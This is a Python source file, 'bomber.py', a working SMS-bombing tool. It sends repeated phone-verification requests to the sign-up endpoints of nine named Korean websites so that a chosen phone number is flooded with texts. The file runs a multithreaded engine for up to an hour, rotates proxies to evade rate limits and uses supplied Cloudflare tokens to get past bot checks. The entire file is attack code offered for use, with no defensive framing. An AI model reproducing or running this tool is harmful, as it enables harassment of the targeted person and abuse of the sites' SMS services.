# bomber.py
# Python 3.11+ | requests 2.31+ | itertools
# 프록시: ip:port 또는 ip:port:user:pass

from __future__ import annotations
import itertools, json, multiprocessing, os, queue, threading, time
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Iterator
from urllib.parse import quote
import requests

# ---------------------------------------------------------------------------
# Proxy rotator
# ---------------------------------------------------------------------------

@dataclass
class Proxy:
    host: str
    port: str
    user: str = ""
    password: str = ""

    def as_dict(self) -> dict:
        if self.user or self.password:
            user = quote(self.user, safe="")
            password = quote(self.password, safe="")
            url = f"http://{user}:{password}@{self.host}:{self.port}"
        else:
            url = f"http://{self.host}:{self.port}"
        return {"http": url, "https": url}

    @staticmethod
    def from_line(line: str) -> "Proxy":
        parts = line.strip().split(":", 3)
        if len(parts) == 2:
            h, p = parts
            return Proxy(h, p)
        h, p, u, pw = parts
        return Proxy(h, p, u, pw)


class ProxyRotator:
    def __init__(self, proxies: list[Proxy]):
        self._cycle: Iterator[Proxy] = itertools.cycle(proxies)
        self._lock = threading.Lock()

    def next(self) -> dict | None:
        with self._lock:
            try:
                return next(self._cycle).as_dict()
            except StopIteration:
                return None


PROXY_FILE = Path(__file__).with_name("proxies.txt")


def parse_proxy_line(line: str) -> Proxy | None:
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    parts = line.split(":", 3)
    if len(parts) == 2:
        host, port = parts
        user = password = ""
    elif len(parts) == 4:
        host, port, user, password = parts
    else:
        return None
    if not host or not port:
        return None
    return Proxy(host, port, user, password)


def load_proxy_file(path: str | Path) -> list[Proxy]:
    lines = Path(path).read_text(encoding="utf-8", errors="replace").splitlines()
    proxies = [proxy for line in lines if (proxy := parse_proxy_line(line))]
    if not proxies:
        raise ValueError("no valid proxies in file")
    return proxies


def _default_proxies() -> list[Proxy]:
    if PROXY_FILE.exists():
        try:
            return load_proxy_file(PROXY_FILE)
        except (OSError, ValueError):
            pass
    return []


DEFAULT_PROXIES = _default_proxies()

# ---------------------------------------------------------------------------
# Site senders — returns (site_name, success: bool, status_or_error: str)
# ---------------------------------------------------------------------------

Result = tuple[str, bool, str]

SESSION_LOCAL = threading.local()
TIMEOUT = (2.0, 5.0)
ONHI_CF_TOKENS = [t.strip() for t in os.getenv("ONHI_CF_TOKENS", "").split(",") if t.strip()]
ONHI_TOKEN_LOCK = threading.Lock()


def _request_timeout():
    deadline = getattr(SESSION_LOCAL, "deadline", None)
    if deadline is None:
        return TIMEOUT
    remaining = deadline - time.monotonic()
    if remaining <= 0:
        raise TimeoutError("job deadline reached")
    return (min(TIMEOUT[0], remaining), min(TIMEOUT[1], remaining))


def _session(proxies: dict | None) -> requests.Session:
    session = getattr(SESSION_LOCAL, "session", None)
    if session is None:
        session = requests.Session()
        SESSION_LOCAL.session = session
    session.proxies.clear()
    if proxies:
        session.proxies.update(proxies)
    return session


def _close(response: requests.Response) -> requests.Response:
    response.content
    response.close()
    return response


def _post(url: str, *, json_body=None, form_body=None,
          headers: dict | None = None, proxies: dict | None = None) -> requests.Response:
    kw: dict = {"timeout": _request_timeout()}
    if json_body is not None:
        kw["json"] = json_body
    if form_body is not None:
        kw["data"] = form_body
    if headers:
        kw["headers"] = headers
    return _close(_session(proxies).post(url, **kw))


def _get(url: str, *, params: dict | None = None,
         headers: dict | None = None, proxies: dict | None = None) -> requests.Response:
    kw: dict = {"params": params, "timeout": _request_timeout()}
    if headers:
        kw["headers"] = headers
    return _close(_session(proxies).get(url, **kw))


def _json(response: requests.Response):
    try:
        return response.json()
    except ValueError:
        return None


def send_albamon(phone: str, proxies: dict | None) -> Result:
    try:
        r = _post(
            "https://bff-general.albamon.com/member/identity/phone-number/send-number",
            json_body={
                "memberType": "PERSONAL",
                "phoneNumberCertificationModeType": "PHONE",
                "certificationPhoneNumberSendTarget": phone,
                "phoneNumberCertificationPathType": "MEMBER_SIGN_UP",
            },
            headers={
                "Accept": "application/json",
                "Content-Type": "application/json",
                "albamon-domain-type": "pc",
            },
            proxies=proxies,
        )
        data = _json(r)
        ok = r.status_code == 200 and isinstance(data, dict) and "sendNumber" in data and "pathType" in data
        detail = "sent" if ok else str(r.status_code)
        return ("albamon", ok, detail)
    except Exception as e:
        return ("albamon", False, str(e))


def send_theminda(phone: str, proxies: dict | None) -> Result:
    try:
        r = _post(
            "https://www.theminda.com/member/register_invite.php",
            form_body={
                "mode": "authCodeSend",
                "authType": "mobile",
                "authText": phone,
                "authCount": "0",
            },
            proxies=proxies,
        )
        data = _json(r)
        ok = data is not None and str(data.get("result", "")).lower() == "success"
        return ("theminda", ok, str(data.get("result") if data else r.status_code))
    except Exception as e:
        return ("theminda", False, str(e))


def send_arcnbook(phone: str, proxies: dict | None) -> Result:
    hyph = f"{phone[:3]}-{phone[3:7]}-{phone[7:]}" if len(phone) == 11 and "-" not in phone else phone
    try:
        _get(
            "https://api.arcnbook.com/user/exists",
            params={"phone": hyph},
            proxies=proxies,
        )
        r = _post(
            f"https://api.arcnbook.com/sms/phoneAuth/{hyph}/send",
            proxies=proxies,
        )
        data = _json(r)
        ok = r.status_code == 201 and isinstance(data, dict) and bool(data.get("expireAt"))
        detail = data.get("expireAt") if isinstance(data, dict) else str(r.status_code)
        return ("arcnbook", ok, str(detail))
    except Exception as e:
        return ("arcnbook", False, str(e))


def _jobkorea_style(name: str, phone: str, proxies: dict | None,
                    origin: str, referer: str, oem: str, check: str) -> Result:
    hyph = f"{phone[:3]}-{phone[3:7]}-{phone[7:]}" if len(phone) == 11 and "-" not in phone else phone
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
    try:
        _get(referer, headers={"User-Agent": ua}, proxies=proxies)
        r = _post(
            f"{origin}/Certify/PhoneEmailCertifyNumCall",
            form_body={
                "UserMobile": hyph,
                "CertifyNum": "",
                "Mem_Type": "GG",
                "OEM_No": oem,
                "CertifytySvc": "1",
                "Certifytype": "2",
                "CheckParamString": check,
            },
            headers={
                "User-Agent": ua,
                "X-Requested-With": "XMLHttpRequest",
                "Accept": "application/json, text/javascript, */*; q=0.01",
                "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                "Origin": origin,
                "Referer": referer,
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
            },
            proxies=proxies,
        )
        data = _json(r)
        code = data.get("ReturnCode") if isinstance(data, dict) else None
        ok = str(code) == "2"
        return (name, ok, str(code if code is not None else r.status_code))
    except Exception as e:
        return (name, False, str(e))


def send_jobkorea(phone: str, proxies: dict | None) -> Result:
    return _jobkorea_style(
        "jobkorea", phone, proxies,
        "https://www.jobkorea.co.kr",
        "https://www.jobkorea.co.kr/Join/M_Regist?OEM_No=1&Org_OEM_No=1",
        "1", "8d3bc0d8e98202294a311db74c5eb05d",
    )


def send_gamejob(phone: str, proxies: dict | None) -> Result:
    return _jobkorea_style(
        "gamejob", phone, proxies,
        "https://www.gamejob.co.kr",
        "https://www.gamejob.co.kr/Join/M_Regist?OEM_No=182",
        "182", "769626b44df216e2a42cdaa57744626f",
    )


def send_alba(phone: str, proxies: dict | None) -> Result:
    try:
        s = _session(proxies)
        _close(s.post(
            "https://sign.alba.co.kr/user/join/UseridDupCheckProc.asp",
            data={"userid": "olltest01"}, timeout=_request_timeout(),
        ))
        r = _post(
            "https://sign.alba.co.kr/user/join/MobileCertSendAjax.asp",
            form_body={
                "userid": "olltest01",
                "htel1": phone[:3],
                "htel2": phone[3:7],
                "htel3": phone[7:],
                "usertype": "P",
            },
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "X-Requested-With": "XMLHttpRequest",
                "Accept": "application/json, text/javascript, */*; q=0.01",
                "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                "Origin": "https://sign.alba.co.kr",
                "Referer": "https://sign.alba.co.kr/user/join/JoinRegFormP.asp",
            },
            proxies=proxies,
        )
        data = _json(r)
        result = str(data.get("RESULT", "")) if isinstance(data, dict) else ""
        ok = len(result) == 64 and all(c in "0123456789abcdef" for c in result)
        return ("alba", ok, result[:12] if ok else str(data.get("MSG", r.status_code) if isinstance(data, dict) else r.status_code))
    except Exception as e:
        return ("alba", False, str(e))


def send_onhi(phone: str, proxies: dict | None) -> Result:
    with ONHI_TOKEN_LOCK:
        token = ONHI_CF_TOKENS.pop(0) if ONHI_CF_TOKENS else ""
    if not token:
        return ("onhi", False, "no-token")
    try:
        _get("https://erp.on-hi.com/signup", proxies=proxies)
        r = _post(
            "https://erp.on-hi.com/signup/certifyCall",
            form_body={"phone": phone, "user_type": "1", "cf_token": token},
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "X-Requested-With": "XMLHttpRequest",
                "Origin": "https://erp.on-hi.com",
                "Referer": "https://erp.on-hi.com/signup",
            },
            proxies=proxies,
        )
        data = _json(r)
        code = str(data.get("resultCode", "")) if isinstance(data, dict) else ""
        ok = code == "00"
        return ("onhi", ok, code or str(r.status_code))
    except Exception as e:
        return ("onhi", False, str(e))


def send_oasis(phone: str, proxies: dict | None) -> Result:
    try:
        r = _get(
            f"https://www.oasis.co.kr/join/sendOtp/{phone}",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "X-Requested-With": "XMLHttpRequest",
                "Accept": "application/json, text/plain, */*",
                "Referer": "https://www.oasis.co.kr/join",
            },
            proxies=proxies,
        )
        data = _json(r)
        ok = r.status_code == 200 and not (
            isinstance(data, dict) and str(data.get("result", data.get("code", ""))).lower() in {"fail", "error", "false"}
        )
        return ("oasis", ok, str(r.status_code))
    except Exception as e:
        return ("oasis", False, str(e))


def send_jikfarm(phone: str, proxies: dict | None) -> Result:
    try:
        r = _post(
            "https://www.jikfarm.kr/Mypage/SendSmsTokenNum",
            json_body={
                "sc_type": "6",
                "sc_htel1": phone[:3],
                "sc_htel2": phone[3:7],
                "sc_htel3": phone[7:],
            },
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "X-Requested-With": "XMLHttpRequest",
                "Accept": "application/json, text/javascript, */*; q=0.01",
                "Content-Type": "application/json; charset=UTF-8",
                "Origin": "https://www.jikfarm.kr",
                "Referer": "https://www.jikfarm.kr/Mypage/Join",
            },
            proxies=proxies,
        )
        data = _json(r)
        ok = r.status_code == 200 and not (
            isinstance(data, dict) and str(data.get("result", data.get("code", ""))).lower() in {"fail", "error", "false"}
        )
        detail = str(data.get("msg", data.get("message", r.status_code))) if isinstance(data, dict) else str(r.status_code)
        return ("jikfarm", ok, detail)
    except Exception as e:
        return ("jikfarm", False, str(e))


SENDERS: dict[str, Callable[[str, dict | None], Result]] = {
    "albamon":   send_albamon,
    "theminda":  send_theminda,
    "arcnbook":  send_arcnbook,
    "jobkorea":  send_jobkorea,
    "gamejob":   send_gamejob,
    "alba":      send_alba,
    "onhi":      send_onhi,
    "oasis":     send_oasis,
    "jikfarm":   send_jikfarm,
}

# ---------------------------------------------------------------------------
# Bomb engine
# ---------------------------------------------------------------------------

@dataclass
class BombConfig:
    phone: str
    sites: list[str] = field(default_factory=lambda: list(SENDERS.keys()))
    seconds: int = 30
    threads: int = 32
    use_proxy: bool = True
    proxies: list[Proxy] = field(default_factory=lambda: list(DEFAULT_PROXIES))


def bomb(cfg: BombConfig, callback: Callable[[Result], None] | None = None,
         stop: threading.Event | None = None) -> list[Result]:
    """
    Runs selected sites for BombConfig.seconds seconds.
    callback(result) is called from the worker thread on each result — safe to
    queue into PyQt signal from here.
    """
    sites = [site for site in cfg.sites if site in SENDERS]
    if not sites:
        return []
    rotator = ProxyRotator(cfg.proxies) if cfg.use_proxy and cfg.proxies else None
    results: list[Result] = []
    lock = threading.Lock()
    workers = max(1, min(int(cfg.threads), 512))
    duration = max(1, min(int(cfg.seconds), 3600))
    deadline = time.monotonic() + duration
    pending: dict = {}
    index = 0

    def work(site: str) -> Result:
        SESSION_LOCAL.deadline = deadline
        if stop and stop.is_set():
            return (site, False, "stopped")
        px = rotator.next() if rotator else None
        return SENDERS[site](cfg.phone, px)

    def collect(done: set) -> None:
        for future in done:
            site = pending.pop(future)
            try:
                res = future.result()
            except Exception as exc:
                res = (site, False, str(exc))
            with lock:
                results.append(res)
            if callback:
                callback(res)

    pool = ThreadPoolExecutor(max_workers=workers)
    interrupted = False
    try:
        while time.monotonic() < deadline and not (stop and stop.is_set()):
            while len(pending) < workers and time.monotonic() < deadline and not (stop and stop.is_set()):
                site = sites[index % len(sites)]
                index += 1
                pending[pool.submit(work, site)] = site
            done, _ = wait(
                pending,
                timeout=max(0.0, deadline - time.monotonic()),
                return_when=FIRST_COMPLETED,
            )
            if done:
                collect(done)
            if stop and stop.is_set():
                interrupted = True
                break
            if time.monotonic() >= deadline:
                interrupted = True
                break
        if pending and not interrupted:
            collect(set(pending))
    finally:
        if interrupted:
            for future in pending:
                future.cancel()
        pool.shutdown(wait=not interrupted, cancel_futures=interrupted)

    return results


def _bomb_child(cfg: BombConfig, stop, output) -> None:
    try:
        results = bomb(cfg, callback=output.put, stop=stop)
        output.put(("__done__", True, str(len(results))))
    except Exception as exc:
        output.put(("__error__", False, str(exc)))


def bomb_hard(cfg: BombConfig, stop: threading.Event | None = None,
              callback: Callable[[Result], None] | None = None,
              grace: float = 0.25) -> list[Result]:
    """Run bomb in a child process and kill it at the deadline or on stop."""
    context = multiprocessing.get_context("spawn")
    child_stop = context.Event()
    output = context.Queue()
    process = context.Process(target=_bomb_child, args=(cfg, child_stop, output), daemon=True)
    process.start()

    results: list[Result] = []

    def drain() -> None:
        while True:
            try:
                item = output.get_nowait()
            except (queue.Empty, EOFError, OSError):
                break
            except Exception:
                break
            if item[0] in ("__done__", "__error__"):
                continue
            results.append(item)
            if callback:
                try:
                    callback(item)
                except Exception:
                    pass

    deadline = time.monotonic() + max(1, min(int(cfg.seconds), 3600))
    while process.is_alive():
        drain()
        if stop is not None and stop.is_set():
            child_stop.set()
            break
        if time.monotonic() >= deadline:
            break
        time.sleep(0.05)

    if process.is_alive():
        process.join(grace)
    if process.is_alive():
        process.terminate()
        process.join(2)
    if process.is_alive():
        process.kill()
        process.join()

    drain()
    return results
